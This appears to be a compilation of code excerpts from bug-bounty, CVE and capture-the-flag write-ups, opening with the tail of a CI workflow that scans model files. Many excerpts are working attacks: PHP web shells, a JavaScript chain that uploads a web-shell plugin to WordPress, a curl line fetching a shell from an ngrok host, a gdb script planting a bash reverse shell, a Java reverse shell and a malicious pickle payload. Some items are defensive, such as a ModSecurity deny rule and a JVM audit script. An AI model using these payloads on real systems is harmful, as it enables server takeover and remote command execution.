      - name: Scan serialized artifacts before anything loads them
        run: |
          pip install --quiet modelscan
          modelscan -p models/current
      - name: Generate AI-BOM
        run: |
          python3 aibom-lab/generate_aibom.py models/current aibom.json
      - name: Enforce AI-BOM policy
        run: python3 aibom-lab/audit_aibom.py aibom.json --sarif aibom.sarif
      - name: Upload findings to Code Scanning
        if: always()
        uses: github/codeql-action/upload-sarif@v3
        with:
          sarif_file: aibom.sarif
      - name: Seal the manifest
        run: cosign sign-blob --yes --bundle aibom.sigstore.json aibom.json
      - uses: actions/upload-artifact@v4
        with:
          name: aibom
          path: |
            aibom.json
            aibom.sigstore.json
```

## 68. Inside Java2Shell (CVE-2026-114938) - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
payload="$(printf 'A%.0s' {1..64})="
curl -s -X POST --data-binary "$payload" http://127.0.0.1:8080/decode | python3 -m json.tool
# {"status":"reproduced","runtime":"25.0.5+8-LTS","input_length":65,
#  "expected_output_size":50,"decoder_rejected":true,
#  "changed_past_expected":62,"first_changed":50,"last_changed":111,
#  "claim":"oob_write_only_not_shell"}
```

## 69. Inside Java2Shell (CVE-2026-114938) - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
# first malformed request on a warmed JVM
{"status":"reproduced",     "changed_past_expected":62, "first_changed":50, "last_changed":111}
# immediately after the IllegalArgumentException
{"status":"not_reproduced", "changed_past_expected":0,  "first_changed":-1, "last_changed":-1}
```

## 70. Inside Java2Shell (CVE-2026-114938) - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
# 1. effective flags and exact runtime of every running JVM
for pid in $(pgrep -f 'java'); do
  echo "== $pid $(tr '\0' ' ' < /proc/$pid/cmdline | cut -c1-120)"
  jcmd "$pid" VM.system_properties 2>/dev/null | grep -E 'java.runtime.version|java.vm.name'
  jcmd "$pid" VM.flags 2>/dev/null | tr ' ' '\n' | grep -E 'UseBASE64Intrinsics|UseAVX'
done
# 2. CPU gate on the host
flags=$(grep -m1 '^flags' /proc/cpuinfo)
for f in avx512f avx512bw avx512vbmi bmi2; do grep -qw "$f" <<<"$flags" \
  && echo "$f present" || echo "$f MISSING"; done
# 3. container images that bundle a JVM
docker ps --format '{{.Names}} {{.Image}}' | while read -r name image; do
  echo "== $name"
  docker run --rm --entrypoint java "$image" -version 2>&1 | head -1
done
```

## 71. Inside Java2Shell (CVE-2026-114938) - SecurityCipher
- Source: `telegram writeups (verbatim excerpts)`

```
# ModSecurity: reject the public trigger shape before it reaches the JVM
SecRule REQUEST_BODY "@rx ^A{63,}=$" \
  "id:100114938,phase:2,deny,status:403,log,\
   msg:'CVE-2026-114938 Java2Shell base64 trigger',\
   tag:'attack-cve-2026-114938'"
```

## 72. - **Author/Published (RSS):** Nitish Mukhiya / Sun, 13 Sep 2026 02:44:26 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
filename = request.args.get('file')
path = safe_join(ROOT, filename)
if not path:
    abort(403)
return send_file(path)
```

## 73. - **Author/Published (RSS):** Khaled Ebrahem / Mon, 02 Nov 2026 18:19:57 GMT
- Source: `telegram writeups (verbatim excerpts)`

```
function y(g) {
    if (s.type !== "file") return;
    let d = new FormData;
    d.append("type", s.type);
    s.mediaType == 1 ? d.append("media_type", "image") :
    s.mediaType == 2 ? d.append("media_type", "audio") :
    s.mediaType == 3 ? d.append("media_type", "video") :
    d.append("media_type", "file");
    d.append("file", g.target.files[0]);
    // ...
    ve.upload({ url: "/files", baseURL: "https://target.com/api/v1", data: d, method: "POST" })
}
```

## 74. Story Of My First RCE :)
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
  $cmd = $_GET["cmd"];
  echo system($cmd);
?>
```

## 75. Best Approach to RCE
- Source: `telegram writeups (verbatim excerpts)`

```
from flask import Flask, Response, request, render_template, request
from random import choice, randint
from string import lowercase
from functools import wraps
app = Flask(__name__)
def calc(recipe):
 global garage
 garage = {}
 try: exec(recipe, garage)
 except: pass
def GCR(func): # Great Calculator of the observable universe and it's infinite timelines
 @wraps(func)
 def federation(*args, **kwargs):
  ingredient = ''.join(choice(lowercase) for _ in range(10))
  recipe = '%s = %s' % (ingredient, ''.join(map(str, [randint(1, 69), choice(['+', '-', '*']), randint(1,69)])))
  if request.method == 'POST':
   ingredient = request.form.get('ingredient', '')
   recipe = '%s = %s' % (ingredient, request.form.get('measurements', ''))
  calc(recipe)
  if garage.get(ingredient, ''):
   return render_template('index.html', calculations=garage[ingredient])
  return func(*args, **kwargs)
 return federation
@app.route('/', methods=['GET', 'POST'])
@GCR
def index():
 return render_template('index.html')
@app.route('/debug')
def debug():
 return Response(open(__file__).read(), mimetype='text/plain')
if __name__ == '__main__':
 app.run('0.0.0.0', port=1337)
```

## 76. Simple Python script that can scan a URL for a Remote Code Execution (RCE) vulnerability.
- Source: `telegram writeups (verbatim excerpts)`

```
import requests
# Set the URL to scan
url = 'http://example.com'
# Set the payload for the RCE vulnerability
payload = '''
<?php
system($_GET['cmd']);
?>
'''
# Send the payload to the URL
response = requests.post(url, data=payload)
# Check the response status code
if response.status_code == 200:
    print('RCE vulnerability found!')
else:
    print('No RCE vulnerability found.')
```

## 77. CVE-2026–93485 Explained: How One WordPress Comment Can Hand Over the Server
- Source: `telegram writeups (verbatim excerpts)`

```
<blockquote cite="a
b"><code>x" onfocus=alert(document.domain) autofocus tabindex=0</code></blockquote>
```

## 78. CVE-2026–93485 Explained: How One WordPress Comment Can Hand Over the Server
- Source: `telegram writeups (verbatim excerpts)`

```
<blockquote cite="a
<p> b"><code>x" onfocus=alert(document.domain) autofocus tabindex=0</code></p></blockquote>
```

## 79. CVE-2026–93485 Explained: How One WordPress Comment Can Hand Over the Server
- Source: `telegram writeups (verbatim excerpts)`

```
<blockquote cite="a <p> b”>
  onfocus=alert(document.domain) autofocus tabindex=0>
```

## 80. CVE-2026–93485 Explained: How One WordPress Comment Can Hand Over the Server
- Source: `telegram writeups (verbatim excerpts)`

```
(async () => {
  // 1. Pull the upload nonce out of the plugin installer form.
  const html = await (await fetch('/wp-admin/plugin-install.php?tab=upload',
                                  { credentials: 'include' })).text();
  const form = new DOMParser().parseFromString(html, 'text/html')
                 .querySelector('form.wp-upload-form');
  const nonce = form.querySelector('[name="_wpnonce"]').value;
// 2. Build a one-file plugin zip in memory, containing a PHP web shell.
  const php = "<?php /* Plugin Name: X */ if (isset($_GET['c'])) system($_GET['c']);";
  const zip = buildStoredZip('x/x.php', php);
  // 3. Submit it straight to the installer - no file editor, no FTP needed.
  const body = new FormData();
  body.append('_wpnonce', nonce);
  body.append('pluginzip', new Blob([zip], { type: 'application/zip' }), 'x.zip');
  await fetch('/wp-admin/update.php?action=upload-plugin',
              { method: 'POST', credentials: 'include', body });
})();
```

## 81. How I Found My First RCE
- Source: `telegram writeups (verbatim excerpts)`

```
#!/bin/bash
if [ $# -eq 0 ]; then
    echo "Usage: $0 <file>"
    exit 1
fi
cat $1 | dnsx -o $1_ok.txt
split -l 15 $1_ok.txt 15_file_
for file in 15_file_*; do
    nohup naabu -list "$file" -p - -o "${file}.out"&
done
```

## 82. Hardcore RCE in leaked PHP source code for $3.000
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
$attachment_location = "shell.txt";
if (file_exists($attachment_location)) {
header($_SERVER["SERVER_PROTOCOL"] . " 200 OK");
header("Cache-Control: public");
header("Content-Type: plane/text");
header("Content-Transfer-Encoding: Binary");
header("Content-Length:".filesize($attachment_location));
header("Content-Disposition: attachment; filename=shell.php");
readfile($attachment_location);
die();
} else {
die("Error: File not found.");
}
```

## 83. Hardcore RCE in leaked PHP source code for $3.000
- Source: `telegram writeups (verbatim excerpts)`

```
cd errors #To go to a writable directory
curl rce.eu.ngrok.io -o shell.php #The command that will download the shell to the vulnerable server
```

## 84. Zsh Exploit
- Source: `telegram writeups (verbatim excerpts)`

```
import pexpect
import sys
import time
def debug_print(msg):
 print(f"[DEBUG] {msg}")
def return_to_gdb(gdb, max_attempts=3, timeout=3):
 """More reliable function to return to GDB prompt"""
 debug_print("Attempting to return to GDB…")
 for attempt in range(max_attempts):
 gdb.sendintr() # Send CTRL+C
 time.sleep(0.5)
 try:
 index = gdb.expect([b'pwndbg>', b'\(gdb\)', pexpect.TIMEOUT], timeout=timeout)
 if index in [0, 1]: # Found either pwndbg> or (gdb) prompt
 debug_print("Successfully returned to GDB")
 return True
 except pexpect.EOF:
 debug_print("Session ended unexpectedly")
 return False
 
 debug_print(f"Attempt {attempt + 1} failed, retrying…")
 
 debug_print("Failed to return to GDB after maximum attempts")
 return False
# Configure pexpect with consistent bytes mode
gdb = pexpect.spawn('gdb - args zsh -f', timeout=30, encoding=None)
gdb.logfile = sys.stdout.buffer
debug_print("Starting GDB with zsh -f…")
try:
 gdb.expect(b'pwndbg>', timeout=10)
 debug_print("GDB started successfully")
except (pexpect.EOF, pexpect.TIMEOUT) as e:
 debug_print(f"GDB failed to start: {str(e)}")
 sys.exit(1)
# Run zsh and handle shell
debug_print("Running zsh…")
gdb.sendline(b'run')
shell_prompts = [b'% ', b'# ', b'\\$ ', b'vuln>', b'vuln% ']
try:
 gdb.expect(shell_prompts + [b'pwndbg>'], timeout=10)
 debug_print("Shell started successfully")
except pexpect.TIMEOUT:
 debug_print("Timeout waiting for shell")
 gdb.sendintr()
 time.sleep(1)
# Shell command execution
if any(prompt in gdb.after for prompt in shell_prompts):
 for cmd in [b'!', b'!!11111111111']:
 debug_print(f"Sending: {cmd.decode('utf-8', errors='replace')}")
 gdb.sendline(cmd)
 try:
 gdb.expect(shell_prompts, timeout=3)
 debug_print("Command executed")
 except pexpect.TIMEOUT:
 debug_print("No response from command")
# Use the new return_to_gdb function
 if not return_to_gdb(gdb):
 debug_print("Critical error - couldn't return to GDB")
 sys.exit(1)
# Memory operations - simplified and more reliable
if b'pwndbg>' in gdb.after:
 mem_commands = [
 b'x/s 0x555555659000',
 b'set {char[120]} 0x555555659000 = "bash -c \\"bash -i >& /dev/tcp/192.168.100.57/4444 0>&1\\""',
 b'set {long}0x7fffffffd868 = 0x7ffff7cc9110',
 b'set $rdi = 0x555555659000',
 b'set $rsp = $rsp - 8',
 b'continue',
 b'set {long}$rsp = 0x55555555a000',
 b'set $rip = 0x7ffff7cc9110',
 b'set $rdi = 0x555555659000',
 b'continue'
 ]
for cmd in mem_commands:
 debug_print(f"Executing: {cmd.decode('utf-8', errors='replace')}")
 gdb.sendline(cmd)
 try:
 if b'continue' in cmd:
 gdb.expect([b'pwndbg>'] + shell_prompts, timeout=15)
 else:
 gdb.expect(b'pwndbg>', timeout=5)
 except pexpect.TIMEOUT:
 debug_print("Timeout - attempting to recover…")
 if not return_to_gdb(gdb):
 debug_print("Failed to recover after timeout")
 break
# Final interactive mode
debug_print("Complete - entering interactive")
try:
 gdb.logfile = None
 gdb.interact()
except Exception as e:
 debug_print(f"Interactive error: {str(e)}")
finally:
 gdb.close()
```

## 85. How I got Two RCE at EPAM-Bounty Program
- Source: `telegram writeups (verbatim excerpts)`

```
String host="Your Ip Here";
int port=Your Port;
String cmd="/bin/bash";
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

## 86. HTML Injection to RCE
- Source: `telegram writeups (verbatim excerpts)`

```
<!DOCTYPE html>
<html>
<head>
	<title>Example Website</title>
</head>
<body>
	<h1>Comments</h1>
	<div id="comments">
		<script>alert("Hello, World!");</script>
	</div>
	<form action="/submit-comment" method="POST">
		<label for="comment">Add a comment:</label><br>
		<textarea name="comment" id="comment" rows="4" cols="50"></textarea><br>
		<input type="submit" value="Submit">
	</form>
</body>
</html
```

## 87. Part II — Turning Agents Into “Sleeper” Agents
- Source: `telegram writeups (verbatim excerpts)`

```
import pickle
import os
# Define a payload class
class Evil:
    def __reduce__(self):
        # This is executed automatically on pickle.load
        return (os.system, ("calc.exe",))
# Serialize payload to file
with open("payload.pkl", "wb") as f:
    pickle.dump(Evil(), f)
print("Payload saved to payload.pkl")
# Unsafe load (will execute payload)
with open("payload.pkl", "rb") as f:
    pickle.load(f)
```

## 88. Lab
- Source: `telegram writeups (verbatim excerpts)`

```
class Product {
    public $desc;
    // Improvement: Type-hint the argument to strictly force a Description object
    public function __construct($default_desc_type, Description $desc) {
        // Improvement: Validate that the property exists before blindly reading it
        if (property_exists($desc, $default_desc_type)) {
            $this->desc = $desc->$default_desc_type;
        } else {
            $this->desc = $desc->HTML_DESC; // Default fallback secure behavior
        }
    }
}
```

## 89. ️ How I Earned a $600 Bug Bounty with Metasploit (Beginner-Friendly Case Study)
- Source: `telegram writeups (verbatim excerpts)`

```
msfconsole
use exploit/multi/http/medialib_deserialization
set RHOSTS 192.168.1.105
set RPORT 80
check
```

## 90. ️ How I Earned a $600 Bug Bounty with Metasploit (Beginner-Friendly Case Study)
- Source: `telegram writeups (verbatim excerpts)`

```
set PAYLOAD cmd/unix/custom
set CMD "echo SAFE_PROOF_123"
run
```

## 91. ️ How I Earned a $600 Bug Bounty with Metasploit (Beginner-Friendly Case Study)
- Source: `telegram writeups (verbatim excerpts)`

```
[*] Exploit completed
SAFE_PROOF_123
```

## 92. ️ How I Earned a $600 Bug Bounty with Metasploit (Beginner-Friendly Case Study)
- Source: `telegram writeups (verbatim excerpts)`

```
POST /medialib/upload HTTP/1.1
Host: store.example.com
Content-Type: application/x-www-form-urlencoded
```

## 93. How to Earn $50k Finding Critical Vulnerabilities in Bug Bounty
- Source: `telegram writeups (verbatim excerpts)`

```
# Example of a command that might be used in an RCE exploit
curl -X POST http://vulnerable-site.com/upload -F "file=@malicious.php"
```

## 94. How to Earn $100k as a Bug Bounty Hunter
- Source: `telegram writeups (verbatim excerpts)`

```
# Simple subdomain enumeration script
import requests
import sys
def enumerate_subdomains(domain):
    with open('wordlist.txt', 'r') as f:
        for line in f:
            subdomain = f"{line.strip()}.{domain}"
            try:
                requests.get(f"https://{subdomain}", timeout=2)
                print(f"Found: {subdomain}")
            except:
                pass
```

## 95. Bug Bounty Hunting
- Source: `telegram writeups (verbatim excerpts)`

```
import os
def download(url):
    os.system("wget -O- {}".format(url))
```

## 96. Bug Bounty Hunting
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
$file = $_GET["page"];
include $file;
?>
```

## 97. Bug Bounty Hunting
- Source: `telegram writeups (verbatim excerpts)`

```
<?php
$file = $_GET["page"];
include "lang/".$file;
?>
```

## 98. CVE-2019–6238
- Source: `telegram writeups (verbatim excerpts)`

```
mkdir test_dir
cd test_dir
mv ../Hello.c Hello.c
clang Hello.c -o Hello
mv Hello /usr/local/bin/Hello
ln -s /usr/local/bin folder
xar -c -v -f poc.xar folder folder/Hello
```

## 99. Threat Hunting for Network Based Attacks - LetsDefend [Part 2]
- Source: `telegram writeups (verbatim excerpts)`

```
CVE : CVE-2020-1350
Detection time : Aug 19, 2024 @ 17:28:39.956
Signature : ET EXPLOIT Microsoft Windows DNS Server SIG Record Parsing RCE Attempt
```

## 100. Pandora | HackTheBox | OSCP Preparation
- Source: `telegram writeups (verbatim excerpts)`

```
☐ web fuzzing server (IIS, Apache, nginx) 
☐ dirsearch (.git) 
☐ applications listed in the .git dump ? check for public exploits 
☐ Do file bruteforcing on web server on starting directory / and on on every new found directory 
☐ Check /robots.txt, /sitemap.xml, /sitemap
☐ Enumerate shares - use EVERY TOOL
☐ Do proper fingerprinting with -sV -sC, nmap vuln scan, wappalyzer, check CMS, check server headers, nc -nvv, check every TCP port etc
☐ Check for public exploits on exploitDB and google
☐ Manually inspect all traffic for site in Burp for web vulns, weird endpoints 
☐ Rescan if you're stuck, verify tools are working properly and you're running them properly
☐ Check UDP ports
```

## 101. Pandora | HackTheBox | OSCP Preparation
- Source: `telegram writeups (verbatim excerpts)`

```
daniel@pandora:/tmp$ python3 CVE-2021-4034.py
[+] Creating shared library for exploit code.
[+] Calling execve()
# id
uid=0(root) gid=1001(daniel) groups=1001(daniel)
```

## 102. POV HTB Writeup
- Source: `telegram writeups (verbatim excerpts)`

```
-p = The plugin to be used. - ViewState (Generates a ViewState using known MachineKey parameters)
-g = gadget chain - TextFormattingRunProperties (This normally generates the shortest payload)
-c - commands to execute
--path = path file vuln to desrialization - /portfolio/contact.aspx
--apppath = /
--decryptionalg = machineKey description from the webconfig
--decryptionkey = decryption key from the webconfig
--validationalg = validation from the webconfig
--validationkey = validationkey from the webconfig
```

## 103. Afrog explained for bug bounty hunters
- Source: `telegram writeups (verbatim excerpts)`

```
figaro@pop-os ~/D/t/afrog (main)> go run /home/figaro/Desktop/tmp/afrog/cmd/afrog/main.go -t https://example.pl
[INF] The reverse connection platform is not configured, which may affect the validation of certain RCE PoCs
[INF] go to `/home/figaro/.config/afrog/afrog-config.yaml` to configure the reverse connection platform
| A F R O G > 2.5.1 - 0.2.05
001 05-25 23:22:45 wordpress-login INFO https://example.pl/wp-login.php
002 05-25 23:22:51 CVE-2017-5487 MEDIUM https://example.pl/wp-json/wp/v2/users/
100% (894/894), 4m0s⏎
```
